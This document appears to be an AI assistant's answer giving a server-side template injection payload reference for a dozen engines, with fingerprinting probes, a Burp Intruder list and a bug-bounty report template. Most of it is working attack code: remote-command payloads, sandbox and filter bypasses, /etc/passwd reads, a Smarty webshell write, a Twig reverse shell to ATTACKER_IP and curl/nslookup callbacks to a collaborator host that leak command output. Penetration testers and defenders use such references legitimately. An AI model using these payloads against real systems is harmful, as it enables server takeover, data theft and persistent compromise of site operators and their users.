Here is the **SSTI payload and bypass reference** in English, using the same grouped plain-text format as the previous lists. Replace `COLLAB` / `COLLABORATOR_DOMAIN` / `TARGET` / `ATTACKER_IP` with your own values.

**Core rule before testing:** **do not stop at `{{7*7}}` returning `49`.** That only proves template evaluation, not exploitability. The finding must identify the engine, then demonstrate **RCE, file read, or sensitive data disclosure** using the engine-specific gadget. The `payload-box/ssti-advanced-payload-list` repository alone contains **2,000+ payloads across 10+ engines**; the lists below are the highest-yield subset for manual and Intruder use.


## 1. Universal Detection and Engine Fingerprinting

### 1a. Polyglot detection probe

Send this in **every** user-controlled field that appears in rendered output. Look for `49` or `7777777` in the response body. Template expressions evaluate **before** HTML encoding, so `49` appears even if the surrounding page is properly escaped.

```text
{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}@(7*7)
```

Per-syntax probes (load these into Intruder as a small detection list):

```text
{{7*7}}
${7*7}
#{7*7}
<%= 7*7 %>
*{7*7}
@(7*7)
{{= 7*7}}
{{7*'7'}}
```

### 1b. Fingerprint decision table

| Rendered result | Likely engine |
|---|---|
| `{{7*7}}` → `49` | Jinja2 (Py), Twig (PHP), Nunjucks (JS), Liquid |
| `{{7*'7'}}` → `7777777` | **Jinja2** (Python string repetition) |
| `{{7*'7'}}` → `49` | **Twig** (PHP numeric coercion) |
| `${7*7}` → `49` | FreeMarker, Velocity, JSP EL, Thymeleaf `${}` |
| `#{7*7}` → `49` | Pug/Jade, Thymeleaf `#{}` |
| `<%= 7*7 %>` → `49` | ERB (Ruby), EJS (JS) |
| `@(7*7)` → `49` | Razor (.NET) |
| `{'Hello'\|upper}` → `HELLO` | Smarty (PHP) |
| `{{html "probe"}}` → `probe` | Go `html/template` |
| `{{ request }}` → WSGIRequest repr | Django templates |

Source: TORCH SSTI wiki decision table; `security-skills` SSTI cheatsheet; `hunt-ssti` fingerprint table.

### 1c. Error-based fingerprinting

Inject malformed expressions to force stack traces naming the engine:

```text
${
{{}}
<%=
%>
${foobar}
{{foobar}}
<%= foobar %>
${7/0}
{{7/0}}
<%= 7/0 %>
```

A Freemarker error names `freemarker.core.*`; a Twig error mentions `Twig\Environment`; a Tornado error shows a Python traceback; `UndefinedError` = Jinja2; `TemplateSyntaxError` = Django; a Handlebars parse error names `handlebars`.


## 2. Jinja2 (Python / Flask / Django)

### 2a. Basic RCE — highest-yield payloads

```jinja2
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{url_for.__globals__['__builtins__']['eval']("__import__('os').popen('id').read()")}}
```

Source: TORCH Jinja2 RCE examples; `hunt-ssti` RCE payloads.

### 2b. Class-walker when `config` is restricted

First enumerate subclasses, find the `subprocess.Popen` index, then use it:

```jinja2
{{''.__class__.__mro__[1].__subclasses__()}}
```

```jinja2
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()[0].strip()}}
```

```jinja2
{{''.__class__.__mro__[1].__subclasses__()[INDEX].__init__.__globals__['os'].popen('id').read()}}
```

Source: TORCH class-walker; `redcat` Jinja2 RCE chains.

### 2c. File read (without `os.popen`)

```jinja2
{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}
{{get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read()}}
```

Source: TORCH file read; `hunt-ssti` file read.

### 2d. Jinja2 filter bypass — when `.`, `[]`, `__`, or keywords are blocked

**Dot blocked → `|attr()`:**

```jinja2
{{''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()}}
```

**`[]` blocked → `.__getitem__()`:**

```jinja2
{{''.__class__.__mro__.__getitem__(1).__subclasses__()}}
```

**`__` blocked → hex or request args:**

```jinja2
{{''\x5f\x5fclass\x5f\x5f}}
{{''[request.args.a]}}          # a=__class__
```

**Quotes blocked → `request.args`:**

```jinja2
{{lipsum.__globals__[request.args.os].popen(request.args.cmd).read()}}
# ?os=os&cmd=id
```

**Keywords (`os`, `popen`) blocked → string concat / replace:**

```jinja2
{{''.__class__.__mro__[1].__subclasses__()[x].__init__.__globals__['o'+'s'].popen('id')}}
{{lipsum.__globals__['so'.replace('s','o')]}}
```

**`request` object join trick (PortSwigger / HackTricks style):**

```jinja2
{{request|attr(["_"*2, "class", "_"*2]|join)}}
{{request|attr(request.args.f|format(request.args.a,request.args.a,request.args.a,request.args.a))}}
```

Source: `redcat` Jinja2 filter bypass; HackTricks join trick.

### 2e. Hardened Jinja2 sandbox — map the blocklist first

Before running RCE payloads on a `SandboxedEnvironment`, probe which dunder attributes are allowed. Test on a class object so `__mro__` etc. exist:

```jinja2
{{ SOMECLASS|attr('__class__') }}
{{ SOMECLASS|attr('__mro__') }}
{{ SOMECLASS|attr('__subclasses__') }}
{{ SOMECLASS|attr('__globals__') }}
{{ SOMECLASS|attr('__builtins__') }}
```

`"invalid template"` = blocked by sandbox. `"'X object' has no attribute 'Y'"` = attribute exists but access is denied by a different rule. Method descriptor `__objclass__` is missed by some sandboxes and reveals the class.

Known CVE-based bypass primitive for older Jinja:

```jinja2
{{ ''.format('{0.__class__}')(x) }}
```

Works on Jinja < 2.10.1 per the `ssti-hunter` agent notes. Also note the `|attr` filter selecting `str.format` was a sandbox breakout vector (CVE-2025-27516 lineage): the sandbox catches direct `str.format` calls but not attribute-filter access to the plain method.


## 3. Twig (PHP / Symfony)

### 3a. Detection and basic info

```twig
{{7*7}}
{{7*'7'}}          {# → 49, not 7777777 #}
{{dump(app)}}
{{dump(_context)}}
{{app.request.server.all|join(',')}}
{{_charset}}
```

Source: PayloadsAllTheThings PHP — Twig; `redcat` Twig info collection.

### 3b. RCE payloads — by Twig version

**Twig 1.x (`registerUndefinedFilterCallback`):**

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**Twig ≥ 1.41 / ≥ 2.10 / ≥ 3.0 (`filter` / `map` / `sort` / `reduce`):**

```twig
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
{{['id',1]|sort('system')|join}}
{{[0]|reduce('system','id')}}
{{['id']|filter('passthru')}}
{{['id']|map('passthru')}}
```

**OOB callback via `filter('system')`:**

```twig
{{['curl http://COLLAB/twig-rce']|filter('system')}}
{{['nslookup COLLAB']|filter('system')}}
```

**Reverse shell (Injectics CTF winning technique):**

```twig
{{["bash -c 'exec /bin/bash -i >& /dev/tcp/ATTACKER_IP/1337 0>&1'",""]|sort('passthru')}}
```

Source: PayloadsAllTheThings Twig RCE block; TORCH Twig sort/passthru reverse shell; `hunt-ssti` Twig OOB.

### 3c. Filter bypass

**Keyword blocked → concatenate with `~`:**

```twig
{{['id']|filter('s'~'y'~'s'~'t'~'e'~'m')}}
```

Source: `redcat` Twig bypass.

### 3d. File read (Symfony only)

```twig
{{'/etc/passwd'|file_excerpt(1,30)}}
{{include("wp-config.php")}}
```

Source: PayloadsAllTheThings Twig file read.

### 3e. Error-based / boolean-based RCE (Twig ≤ 1.19 and newer)

```twig
{{_self.env.registerUndefinedFilterCallback("shell_exec")}}{{1/(_self.env.getFilter("id && echo UniqueString")|trim('\n') ends with "UniqueString")}}
```

```twig
{{1/({"id && echo UniqueString":"shell_exec"}|map("call_user_func")|join|trim('\n') ends with "UniqueString")}}
```

Source: PayloadsAllTheThings Twig error/boolean RCE block.


## 4. FreeMarker (Java)

### 4a. Detection

```freemarker
${7*7}
${"freemarker".toUpperCase()}
```

Source: `redcat` FreeMarker detection.

### 4b. RCE — `Execute` utility (the documented technique)

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}
```

Source: TORCH FreeMarker RCE; `hunt-ssti` FreeMarker RCE.

### 4c. `ObjectConstructor` → `ProcessBuilder`

```freemarker
${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.ProcessBuilder","id".split(" ")).start()}
```

Source: `redcat` ObjectConstructor chain.

### 4d. `JythonRuntime`

```freemarker
${"freemarker.template.utility.JythonRuntime"?new()("__import__('os').popen('id').read()")}
```

Source: `redcat` JythonRuntime chain.

### 4e. OOB via Java reflection (when `Execute` is blocked)

```freemarker
${"".getClass().forName("java.lang.Runtime").getMethod("exec","".getClass()).invoke("".getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"curl http://COLLAB/fm-rce")}
```

Source: `hunt-ssti` FreeMarker OOB.

### 4f. Sandbox / CVE note

`freemarker.template.utility.Execute` availability depends on `TemplateClassResolver`. Recent CVEs (CVE-2026-94109, CVE-2025-64087) show stored SSTI in FreeMarker portlets when `new` and `Execute` are available and no sandbox is configured.


## 5. Velocity (Java)

### 5a. Detection

```velocity
#set($a=7*7)${a}
${7*7}
```

Source: PortSwigger engine summary; `redcat` detection table.

### 5b. RCE — `Runtime.exec` via reflection

```velocity
#set($e="")#set($run=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null))#set($p=$run.exec("id"))
```

Shorter form commonly used in reports:

```velocity
#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
```

Source: TORCH Velocity RCE; `hunt-ssti` Velocity equivalent; `redcat` Velocity section.

### 5c. Velocity-Tools `$class` shortcut

```velocity
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
```

Source: Velocity specialist agent notes.

### 5d. Capturing command output (for proof)

```velocity
#set($out=$process.getInputStream())
#foreach($i in [1..$out.available()])... #end
```

Source: HackTricks Velocity output capture.


## 6. Thymeleaf (Java / Spring Boot)

### 6a. Detection and SpEL execution

```thymeleaf
${7*7}
*{7*7}
__${7*7}__::.x
```

`*{}` and `${}` evaluate SpringEL. The `__...__` preprocessing expression is the classic **fragment/view-name injection** path.

### 6b. RCE — `T(java.lang.Runtime)`

```thymeleaf
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
```

Source: SSTI cheatsheet Thymeleaf RCE.

### 6c. Sandbox bypass notes

Thymeleaf 3.1+ restricts `new` keyword and `java.*` packages in some configurations. A documented bypass swapped the space after `new` for a **tab character** (CVE-2026-40478), and the blocklist stopped at `java.*` without covering Spring’s own classes.


## 7. Smarty (PHP)

### 7a. Detection

```smarty
{'Hello'|upper}
{$smarty.version}
```

Source: TORCH Smarty detection; PayloadsAllTheThings Smarty.

### 7b. RCE

```smarty
{system('id')}
{php}system('id');{/php}          {# older Smarty #}
{system('ls')}
{system('cat index.php')}
```

Write a PHP webshell via Smarty internal file write:

```smarty
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']); ?>",self::clearConfig())}
```

Source: PayloadsAllTheThings Smarty RCE; SSTI cheatsheet Smarty.

### 7c. Obfuscated Smarty RCE (when `system` is filtered)

```smarty
{{passthru(implode(Null,array_map(chr(99)|cat:chr(104)|cat:chr(114),[105,100])))}}
```

Source: PayloadsAllTheThings Smarty obfuscation.


## 8. ERB (Ruby on Rails)

### 8a. Detection

```erb
<%= 7*7 %>
```

### 8b. RCE

```erb
<%= system("id") %>
<%= `id` %>
<%= IO.popen("id").read %>
<%= Open3.popen3('curl http://COLLAB/erb-blind').read %>
```

Source: PortSwigger walkthrough ERB RCE; SSTI cheatsheet ERB; `hunt-ssti` ERB OOB.


## 9. Pug / Jade (Node.js)

### 9a. Detection

```pug
#{7*7}
```

### 9b. RCE — `child_process` via `global.process`

```pug
#{global.process.mainModule.require('child_process').execSync('id')}
#{root.process.mainModule.require('child_process').spawnSync('cat',['/etc/passwd']).stdout}
```

Source: Cyber-Library Pug SSTI; HackTricks Jade payload.


## 10. Handlebars / Nunjucks / EJS (JavaScript)

### 10a. Handlebars

Handlebars ≥ 4.6 blocks classic prototype-chain gadget by default. Reachable on older pinned versions or when `allowProtoMethodsByDefault: true`.

```handlebars
{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').execSync('id');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}
```

The **AST-based RCE** route works on modern Handlebars when the application calls `Handlebars.compile(userInput)` and the body parser accepts JSON/nested urlencoded data.

### 10b. Nunjucks

```nunjucks
{{ range.constructor("return global.process.mainModule.require('child_process').execSync('id')")() }}
```

Source: SSTI cheatsheet Nunjucks.

### 10c. EJS

```ejs
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

Source: SSTI cheatsheet EJS.


## 11. Mako (Python) and Razor (.NET)

### 11a. Mako

```mako
${ __import__('os').popen('id').read() }
${ self.module.cache.util.os.popen('id').read() }
```

Source: SSTI cheatsheet Mako.

### 11b. Razor

```razor
@{ System.Diagnostics.Process.Start("cmd","/c id"); }
```

Source: SSTI cheatsheet Razor.


## 12. Blind SSTI — OOB Confirmation

When output is not reflected, use DNS or HTTP callbacks. This is critical for **email templates, PDF generators, and stored SSTI in admin panels** where you cannot see the rendered result.

**Jinja2 DNS:**

```jinja2
{{lipsum.__globals__.os.popen('nslookup $(whoami).COLLAB').read()}}
```

**Twig HTTP:**

```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("curl http://COLLAB/blind-ssti")}}
```

**FreeMarker HTTP:**

```freemarker
${"".getClass().forName("java.lang.Runtime").getMethod("exec","".getClass()).invoke("".getClass().forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"curl http://COLLAB/blind-fm")}
```

**ERB HTTP:**

```erb
<%= Open3.popen3('curl http://COLLAB/erb-blind').read %>
```

Source: `hunt-ssti` blind OOB payloads; `hunt-ssti` OOB Jinja2.


## 13. Burp Intruder Payload List — Direct Load

Load these lines into Intruder’s Simple list, targeting every parameter that appears in rendered output. Use `Grep - Match` rules: `49`, `7777777`, `uid=`, `root:x:0:0:`, `COLLAB`.

```text
{{7*7}}
${7*7}
#{7*7}
<%= 7*7 %>
*{7*7}
@(7*7)
{{7*'7'}}
{{config}}
{{self}}
${"freemarker".toUpperCase()}
{{_self}}
{{_charset}}
{$smarty.version}
{'Hello'|upper}
${T(java.lang.Runtime).getRuntime().exec('id')}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{lipsum.__globals__.os.popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{''|attr('__class__')|attr('__mro__')}}
{{request|attr(["_"*2,"class","_"*2]|join)}}
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.ObjectConstructor"?new()("java.lang.ProcessBuilder","id".split(" ")).start()}
#set($e="")#set($run=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null))#set($p=$run.exec("id"))
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")
{system('id')}
{php}system('id');{/php}
<%= system("id") %>
<%= `id` %>
#{global.process.mainModule.require('child_process').execSync('id')}
{{ range.constructor("return global.process.mainModule.require('child_process').execSync('id')")() }}
<%= global.process.mainModule.require('child_process').execSync('id') %>
${ __import__('os').popen('id').read() }
@{ System.Diagnostics.Process.Start("cmd","/c id"); }
{{lipsum.__globals__.os.popen('nslookup $(whoami).COLLAB').read()}}
```

**Intruder strategy:** first send the polyglot probe (`{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}@(7*7)`) to every candidate field. If `49` appears, send `{{7*'7'}}` to distinguish Jinja2 (`7777777`) from Twig (`49`), then switch to the **engine-specific RCE block** above. Do not cycle through all engines blindly — the fingerprint step narrows the list dramatically. For blind endpoints, skip straight to the OOB payloads with a fresh listener.


## 14. Final Report Template

**Title**
Server-Side Template Injection in `[parameter]` at `[endpoint]` leading to remote code execution

**Severity**
`[Critical]` — SSTI with confirmed RCE is generally Critical; file read or config disclosure without exec is High.

**Summary**
The application embeds user-controlled input from `[parameter]` directly into a server-side template rendered by `[engine]`. The template engine interprets the injected expression as code, allowing arbitrary command execution or sensitive file read.

**Affected Asset**
- URL: `https://[target]/[path]?[parameter]=[value]`
- Parameter: `[parameter]`
- Engine: `[Jinja2 / Twig / FreeMarker / Velocity / Thymeleaf / ERB / Smarty / Pug / Handlebars / ...]`
- Confirmation channel: `[in-band output / error-based / time-based / OOB DNS or HTTP]`

**Steps to Reproduce**
1. Inject the polyglot probe `{{7*7}}${7*7}#{7*7}<%= 7*7 %>*{7*7}@(7*7)` and observe `49` in the response.
2. Fingerprint with `{{7*'7'}}` or an engine-specific syntax probe.
3. Run the engine-specific RCE payload from sections 2–11 and confirm `uid=` or command output.
4. For blind endpoints, confirm with the OOB payload and show the listener log.
5. Demonstrate file read (`/etc/passwd`) or environment disclosure if RCE is restricted.

**Impact**
- Remote code execution as the web application user.
- Read application source, secrets, and environment variables.
- Access internal services and cloud metadata.
- Persistent compromise if the injection is stored (email templates, CMS previews, report generators).

**Remediation**
- Do not concatenate user input into template strings. Pass it as a **data variable** to a fixed template (`template.render(name=user_input)`).
- Use a sandboxed template environment where available (e.g., Jinja2 `SandboxedEnvironment`).
- Restrict template engine utility classes (`Execute`, `ObjectConstructor`, `JythonRuntime`) via `TemplateClassResolver` or equivalent.
- Apply an allowlist on template names and expressions; never let user input become a view name or fragment selector.
- Run the template engine with least privilege and disable unnecessary built-in gadgets.

**References**
- PortSwigger Web Security Academy: Server-Side Template Injection (7 labs across ERB, Tornado, FreeMarker, Handlebars, Django).
- PayloadsAllTheThings: Server-Side Template Injection.
- HackTricks: SSTI.
- `payload-box/ssti-advanced-payload-list` — 2,000+ payloads across Jinja2, Twig, Smarty, Thymeleaf, FreeMarker, Velocity, ERB, Pug, EJS, and polyglots.
- TORCH SSTI wiki; `hunt-ssti` skill; `ssti-hunter` agent notes.


**Sources used for this reference**
TORCH SSTI wiki (detection table, engine fingerprinting, Twig/FreeMarker/Velocity/Smarty RCE); `security-skills` SSTI per-engine cheatsheet (Jinja2, Twig, FreeMarker, Velocity, Smarty, Thymeleaf, ERB, Nunjucks, EJS, Razor, Mako); PayloadsAllTheThings PHP — Twig and Smarty sections; `payload-box/ssti-advanced-payload-list` (2,000+ payloads, Intruder-ready, 10+ engines); `hunt-ssti` skill (fingerprinting, OOB, engine RCE); `redcat` SSTI reference (Jinja2 filter bypass, Twig/FreeMarker/Velocity RCE); `ssti-hunter` agent notes (Jinja2 sandbox mapping, CVE primitives); PortSwigger SSTI walkthrough (ERB, Tornado, FreeMarker, Handlebars, Django); CVE-2025-27516 Jinja2 `|attr` sandbox breakout; CVE-2026-94109 FreeMarker stored SSTI; CVE-2026-40478 Thymeleaf tab-character sandbox bypass; Handlebars AST-based RCE on modern versions; Pug/Jade `child_process` RCE.
